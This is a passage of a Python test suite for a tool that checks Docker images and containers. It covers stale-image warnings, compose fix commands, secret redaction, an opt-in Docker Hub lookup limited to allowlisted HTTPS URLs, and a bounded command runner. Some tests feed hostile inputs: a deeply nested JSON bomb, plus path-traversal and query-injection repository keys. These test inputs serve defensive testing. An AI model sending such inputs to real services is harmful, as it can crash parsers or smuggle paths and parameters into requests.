        running = self.docker.image(1, [], age_days=20)
        self.docker.image(2, ["nginx:latest"], created="1970-01-01T00:00:00Z")
        self.docker.container(1, "web", running, "nginx")
        self.assertEqual(self.docker_findings(self.scan()), {})

    def test_a_replaced_copy_over_a_year_old_is_a_warning(self):
        self.web_container(age_days=500, newer=True)
        self.assertEqual(self.docker_findings(self.scan())["docker:image:web"]["level"], "warning")

    def test_a_stopped_container_is_not_reported(self):
        self.web_container(age_days=500, running=False)
        self.assertEqual(self.docker_findings(self.scan()), {})

    def test_a_pinned_image_is_never_called_replaced_and_offers_no_pull(self):
        old = self.docker.image(1, [], age_days=400, digests=["redis@" + image_id(1)])
        self.docker.image(2, ["redis:latest"], age_days=1)
        self.docker.container(1, "cache", old, "redis@" + image_id(1))
        finding = self.docker_findings(self.scan())["docker:image:cache"]
        self.assertEqual(finding["kind"], "docker-image-old")
        self.assertTrue(finding["params"]["pinned"])
        self.assertIsNone(finding["fix"])

    def test_a_pinned_compose_container_offers_no_pull_that_would_fetch_the_same_copy(self):
        folder = os.path.join(self.machine.home, "site")
        os.makedirs(folder)
        old = self.docker.image(1, [], age_days=400, digests=["redis@" + image_id(1)])
        self.docker.container(1, "cache", old, "redis@" + image_id(1), project="site", folder=folder)
        finding = self.docker_findings(self.scan())["docker:image:cache"]
        self.assertTrue(finding["params"]["pinned"] and finding["params"]["compose"])
        self.assertIsNone(finding["fix"])

    def test_a_container_started_from_an_image_id_offers_no_pull_of_that_id(self):
        for reference in ("0123456789ab", image_id(1)):
            with self.subTest(reference):
                self.docker = FakeDocker()
                self.machine.routes["docker container"] = self.machine.routes["docker image"] = self.docker
                old = self.docker.image(1, ["nginx:latest"], age_days=400)
                self.docker.container(1, "web", old, reference)
                finding = self.docker_findings(self.scan())["docker:image:web"]
                self.assertIsNone(finding["fix"])
                self.assertEqual(finding["params"]["image"], "image " + image_id(1)[7:19])

    def test_a_compose_container_gets_the_compose_command_and_its_folder_as_evidence(self):
        folder = os.path.join(self.machine.home, "site")
        os.makedirs(folder)
        # A project started with `docker compose -p custom-name`: the folder alone would name another project.
        self.web_container(age_days=400, project="custom-name", folder=folder)
        finding = self.docker_findings(self.scan())["docker:image:web"]
        self.assertEqual(finding["fix"], "docker compose -p custom-name pull && docker compose -p custom-name up -d")
        self.assertTrue(finding["params"]["compose"])
        self.assertEqual(finding["evidence"]["openPath"], folder)
        self.assertEqual(finding["evidence"]["openKind"], "folder")

    def test_unused_unnamed_images_are_quiet_from_one_gigabyte_and_silent_below(self):
        self.docker.image(5, [], size=900 * 1024 ** 2)
        self.assertEqual(self.docker_findings(self.scan()), {})
        self.docker.image(6, [], size=5 * 1024 ** 3)
        finding = self.docker_findings(self.scan())["docker:dangling"]
        self.assertEqual((finding["kind"], finding["level"], finding["fix"]), ("docker-dangling-images", "quiet", "docker image prune"))
        self.assertEqual(finding["params"], {"gb": 5})
        self.assertIn("2 unused images with no name, 5.9 GB", finding["evidence"]["proof"])

    def test_an_unnamed_image_a_container_still_uses_is_not_counted_as_unused(self):
        held = self.docker.image(5, [], size=5 * 1024 ** 3)
        self.docker.container(5, "old-job", held, "job", running=False)
        self.assertNotIn("docker:dangling", self.docker_findings(self.scan()))

    def test_switching_the_docker_check_off_runs_no_docker_command_of_its_own(self):
        self.web_container(age_days=400)
        code, out, _ = self.machine.invoke("config", "--set", "docker=off")
        self.assertEqual(code, 0)
        self.assertIs(json.loads(out)["docker"], False)
        self.assertEqual(self.docker_findings(self.scan()), {})
        self.assertEqual([a[1] for a in self.docker_commands()], ["ps"])

    def test_the_cli_accepts_both_docker_switches_and_refuses_a_bad_value(self):
        self.assertIs(model.DEFAULT_CONFIG["docker"], True)
        self.assertIs(model.DEFAULT_CONFIG["docker_updates"], False)
        for name in ("docker", "docker_updates"):
            for value, expected in (("on", True), ("off", False)):
                code, out, _ = self.machine.invoke("config", "--set", f"{name}={value}")
                self.assertEqual(code, 0)
                self.assertIs(json.loads(out)[name], expected)
        code, _, err = self.machine.invoke("config", "--set", "docker_updates=sometimes")
        self.assertNotEqual(code, 0)
        self.assertIn("on or off", err)


# ---- fingerprints, snoozes, dismissals and drift


class LifecycleTests(DockerCase):
    def test_the_fingerprint_holds_as_days_pass_and_changes_when_the_image_crosses_a_year(self):
        self.web_container(age_days=200)
        first = self.docker_findings(self.scan())["docker:image:web"]["fingerprint"]
        later = self.docker_findings(self.scan(now=NOW + 30 * DAY))["docker:image:web"]["fingerprint"]
        self.assertEqual(first, later)
        crossed = self.docker_findings(self.scan(now=NOW + 170 * DAY))["docker:image:web"]
        self.assertEqual(crossed["level"], "warning")
        self.assertNotEqual(crossed["fingerprint"], first)

    def test_a_dismissed_old_image_stays_dismissed_until_the_container_gets_another_image(self):
        self.web_container(age_days=200)
        doc = self.scan()
        finding = self.docker_findings(doc)["docker:image:web"]
        self.assertEqual((finding["canDismiss"], finding["dismissBlock"], finding["canPin"]), (True, None, False))
        code, _, err = self.machine.invoke("dismiss", "docker:image:web", "--expect", finding["fingerprint"])
        self.assertEqual(code, 0, err)
        self.assertTrue(self.docker_findings()["docker:image:web"]["dismissed"])
        self.assertTrue(self.docker_findings(self.scan(now=NOW + DAY))["docker:image:web"]["dismissed"])
        self.docker.image(3, [], age_days=250)
        self.docker.containers[0]["image"] = image_id(3)
        doc = self.scan(now=NOW + 2 * DAY)
        self.assertFalse(self.docker_findings(doc)["docker:image:web"]["dismissed"])
        self.assertIn({"id": "docker:image:web", "reason": "changed"}, doc["summary"]["woke"])

    def test_a_snooze_wakes_when_the_old_image_becomes_a_year_old(self):
        self.web_container(age_days=300)
        self.scan()
        self.assertEqual(self.machine.invoke("snooze", "docker:image:web", "--days", "30")[0], 0)
        self.assertTrue(self.docker_findings(self.scan(now=NOW + DAY))["docker:image:web"]["snoozed"])
        doc = self.scan(now=NOW + 70 * DAY)
        self.assertFalse(self.docker_findings(doc)["docker:image:web"]["snoozed"])

    def test_a_new_container_finding_is_drift_and_a_recreated_container_resolves_it(self):
        self.scan()
        self.web_container(age_days=200)
        doc = self.scan(now=NOW + DAY)
        self.assertIn("docker:image:web", doc["drift"]["newIds"])
        self.assertTrue(self.docker_findings(doc)["docker:image:web"]["new"])
        fresh = self.docker.image(4, ["nginx:latest"], age_days=1)
        self.docker.images[image_id(1)]["tags"] = []
        self.docker.containers[0]["image"] = fresh
        doc = self.scan(now=NOW + 2 * DAY)
        self.assertIn("docker:image:web", doc["drift"]["resolvedIds"])

    def test_a_snooze_is_kept_while_docker_cannot_be_read_and_dropped_once_it_is_gone(self):
        self.web_container(age_days=200)
        self.scan()
        self.machine.invoke("snooze", "docker:image:web", "--days", "30")
        self.docker.fail = (1, "", "Cannot connect to the Docker daemon. Is the docker daemon running?")
        self.scan(now=NOW + DAY)
        stored = self.stored_snoozes()
        self.assertIn("docker:image:web", stored)
        self.docker.fail = None
        self.docker.containers = []
        self.scan(now=NOW + 2 * DAY)
        stored = self.stored_snoozes()
        self.assertNotIn("docker:image:web", stored)


# ---- redaction


class RedactionTests(DockerCase):
    def test_no_planted_secret_reaches_the_document_the_status_output_or_a_command(self):
        folder = os.path.join(self.machine.home, "site")
        os.makedirs(folder)
        self.web_container(age_days=400, project="site", folder=folder)
        self.docker.image(5, [], size=3 * 1024 ** 3)
        self.scan()
        _, status, _ = self.machine.invoke("status", "--json")
        outputs = [json.dumps(self.machine.document()), status, json.dumps(self.docker_commands())]
        for text in outputs:
            for secret in SECRETS:
                self.assertNotIn(secret, text)
        self.assertNotIn("API_TOKEN", outputs[0])
        self.assertNotIn("--password", outputs[0])

    def test_a_key_shaped_container_name_or_tag_is_redacted_in_every_field(self):
        image = self.docker.image(1, [f"{SECRET.lower()}:latest"], age_days=400)
        self.docker.container(1, SECRET, image, f"{SECRET.lower()}:latest")
        doc = self.scan()
        text = json.dumps(self.docker_findings(doc)) + json.dumps(doc["drift"])
        self.assertNotIn(SECRET, text)
        self.assertNotIn(SECRET.lower(), text)
        self.assertIn("[redacted]", text)

    def test_a_command_that_would_need_redacting_is_not_offered_at_all(self):
        # "[redacted]" pasted into a shell is a pattern that can match a one-letter file name,
        # so a command with a key-shaped name in it is dropped, never offered half-hidden.
        folder = os.path.join(self.machine.home, "site")
        os.makedirs(folder)
        project = SECRET.lower().replace(".", "")
        key_image = self.docker.image(1, [f"{SECRET.lower()}:latest"], age_days=400)
        self.docker.container(1, "web", key_image, f"{SECRET.lower()}:latest")
        self.docker.container(2, "app", key_image, "nginx", project=project, folder=folder)
        found = self.docker_findings(self.scan())
        self.assertEqual((found["docker:image:web"]["fix"], found["docker:image:app"]["fix"]), (None, None))
        self.assertNotIn(SECRET.lower(), json.dumps(found))


# ---- the opt-in Docker Hub check


def hub_page(digest):
    return json.dumps({"name": "latest", "digest": digest, "images": [{"architecture": "amd64"}]})


class HubTests(DockerCase):
    URL = dockerhub.URL + "library/nginx/tags/latest"

    def test_off_by_default_it_never_asks_docker_hub(self):
        self.web_container(age_days=20)
        self.scan()
        self.assertEqual(self.hub_calls, [])
        self.assertNotIn(docker.HUB_TOOL_ID, self.docker_findings())

    def test_on_a_newer_copy_online_is_its_own_quiet_finding_and_nothing_is_pulled(self):
        self.set_switches("docker_updates")
        self.web_container(age_days=20)
        self.hub[self.URL] = hub_page(image_id(9))
        found = self.docker_findings(self.scan())
        self.assertEqual(self.hub_calls, [self.URL])
        update = found["docker:update:web"]
        self.assertEqual((update["kind"], update["level"], update["fix"]), ("docker-image-update", "quiet", "docker pull nginx"))
        self.assertNotIn("docker:image:web", found)
        self.assertFalse(any("pull" in argv for argv in self.docker_commands()))

    def test_the_same_copy_online_or_no_public_page_is_silent(self):
        self.set_switches("docker_updates")
        self.web_container(age_days=20)
        for answer in (hub_page(image_id(1)), web.NotFound(self.URL), json.dumps({"name": "latest"})):
            with self.subTest(answer):
                self.hub[self.URL] = answer
                self.scan(now=NOW + len(self.hub_calls) * 2 * DAY)
                self.assertEqual(self.docker_findings(), {})

    def test_an_old_image_with_a_newer_copy_online_is_one_card_that_cites_docker_hub(self):
        self.set_switches("docker_updates")
        self.web_container(age_days=400)
        self.hub[self.URL] = hub_page(image_id(9))
        found = self.docker_findings(self.scan())
        self.assertEqual(list(found), ["docker:image:web"])
        self.assertIn("Docker Hub: library/nginx:latest has a newer copy", found["docker:image:web"]["evidence"]["proof"])

    def test_docker_hub_unreachable_is_a_quiet_notice_that_changes_no_local_finding(self):
        self.set_switches("docker_updates")
        self.web_container(age_days=400)
        self.hub[self.URL] = hub_page(image_id(9))
        before = self.docker_findings(self.scan())["docker:image:web"]["fingerprint"]
        self.hub[self.URL] = OSError("offline")
        found = self.docker_findings(self.scan(now=NOW + 2 * DAY))
        self.assertEqual(found["docker:image:web"]["fingerprint"], before)
        self.assertEqual((found[docker.HUB_TOOL_ID]["kind"], found[docker.HUB_TOOL_ID]["level"]),
                         ("tool-docker-hub-unavailable", "quiet"))

    def test_an_update_snooze_is_kept_while_docker_hub_cannot_be_reached(self):
        self.set_switches("docker_updates")
        self.web_container(age_days=20)
        self.hub[self.URL] = hub_page(image_id(9))
        self.scan()
        self.machine.invoke("snooze", "docker:update:web", "--days", "30")
        self.hub[self.URL] = OSError("offline")
        self.scan(now=NOW + 2 * DAY)
        self.assertIn("docker:update:web", self.stored_snoozes())

    def test_a_hostile_deeply_nested_answer_is_hub_unavailable_and_the_scan_still_finishes(self):
        # About 600 KB, under the 1 MiB cap, and nested deeper than Python's JSON reader can follow.
        self.set_switches("docker_updates")
        self.web_container(age_days=400)
        self.hub[self.URL] = "[" * 300_000 + "]" * 300_000
        self.assertLess(len(self.hub[self.URL]), dockerhub.MAX_RESPONSE)
        found = self.docker_findings(self.scan())
        self.assertEqual(found[docker.HUB_TOOL_ID]["kind"], "tool-docker-hub-unavailable")
        self.assertEqual(found["docker:image:web"]["level"], "warning")
        with self.assertRaises(parse.ParseError):
            dockerhub.parse_tag('{"digest":' + "[" * 300_000 + "]" * 300_000 + "}")

    def test_answers_are_cached_for_a_day(self):
        self.set_switches("docker_updates")
        self.web_container(age_days=20)
        self.hub[self.URL] = hub_page(image_id(9))
        self.scan()
        self.scan(now=NOW + 3600)
        self.assertEqual(len(self.hub_calls), 1)
        self.scan(now=NOW + DAY + 1)
        self.assertEqual(len(self.hub_calls), 2)

    def test_only_docker_hub_tags_with_a_known_digest_are_asked_about_at_most_twenty(self):
        self.set_switches("docker_updates")
        for n in range(25):
            self.docker.image(n + 1, [f"team/app{n}:1"], age_days=5)
            self.docker.container(n + 1, f"c{n}", image_id(n + 1), f"team/app{n}:1")
        self.docker.image(40, ["ghcr.io/owner/app:1"], age_days=5)
        self.docker.container(40, "elsewhere", image_id(40), "ghcr.io/owner/app:1")
        self.docker.image(41, ["local:dev"], age_days=5, digests=[])
        self.docker.container(41, "built-here", image_id(41), "local:dev")
        self.docker.image(42, [], age_days=5, digests=["redis@" + image_id(42)])
        self.docker.container(42, "pinned", image_id(42), "redis@" + image_id(42))
        for n in range(25):
            self.hub[dockerhub.URL + f"team/app{n}/tags/1"] = hub_page(image_id(n + 1))
        self.scan()
        self.assertEqual(len(self.hub_calls), dockerhub.MAX_LOOKUPS)
        self.assertTrue(all(url.startswith("https://hub.docker.com/v2/repositories/team/app") for url in self.hub_calls))
        self.assertNotIn(docker.UPDATE_PREFIX, model.settled({
            **support.facts(config={**model.DEFAULT_CONFIG, "docker_updates": True}),
            "docker_posture": {**docker.off("ok"), "complete": True,
                               "hub": {"state": "ok", "complete": False, "latest": {}}},
        }))

    def test_the_hub_fetch_reaches_only_hub_docker_com_over_https(self):
        for url in ("https://api.osv.dev/v1/query", "http://hub.docker.com/v2/", "https://hub.docker.com:8443/v2/",
                    "https://registry-1.docker.io/v2/library/nginx/manifests/latest"):
            with self.assertRaises(ValueError, msg=url):
                collect.fetch_docker_hub(url)
        with self.assertRaises(ValueError):
            web.check_url("https://hub.docker.com/v2/", web.ALLOWED_HOSTS)

    def test_a_bad_key_never_becomes_a_url_and_a_bad_page_counts_as_failed(self):
        for key in ("library/nginx", "../x:1", "a/b/c:1", "library/nginx:latest?x=1", "Library/Nginx:1"):
            with self.assertRaises(ValueError, msg=key):
                dockerhub.url_for(key)
        for page in ("[]", "not json", "x" * (dockerhub.MAX_RESPONSE + 1)):
            with self.assertRaises(parse.ParseError, msg=page[:20]):
                dockerhub.parse_tag(page)
        self.assertIsNone(dockerhub.parse_tag(json.dumps({"digest": "sha256:short"})))


# ---- the bounded command runner


class RunnerTests(unittest.TestCase):
    def python(self, code):
        return [sys.executable, "-c", code]

    def test_a_command_returns_its_exit_code_and_both_streams(self):
        code, out, err = collect.run_command(self.python("import sys; print('out'); print('err', file=sys.stderr); sys.exit(3)"), 10)
        self.assertEqual((code, out, err), (3, "out\n", "err\n"))

    def test_a_command_that_prints_too_much_is_stopped(self):
        with self.assertRaises(collect.OutputTooLarge):
            collect.run_command(self.python("import sys\nwhile True: sys.stdout.write('x' * 65536)"), 10, limit=1024 * 1024)

    def test_a_command_that_runs_too_long_is_stopped(self):
        with self.assertRaises(subprocess.TimeoutExpired):
            collect.run_command(self.python("import time; time.sleep(30)"), 0.5)

    def test_a_missing_program_is_file_not_found(self):
        with self.assertRaises(FileNotFoundError):
            collect.run_command(["omakeel-no-such-program"], 5)


if __name__ == "__main__":
    unittest.main()
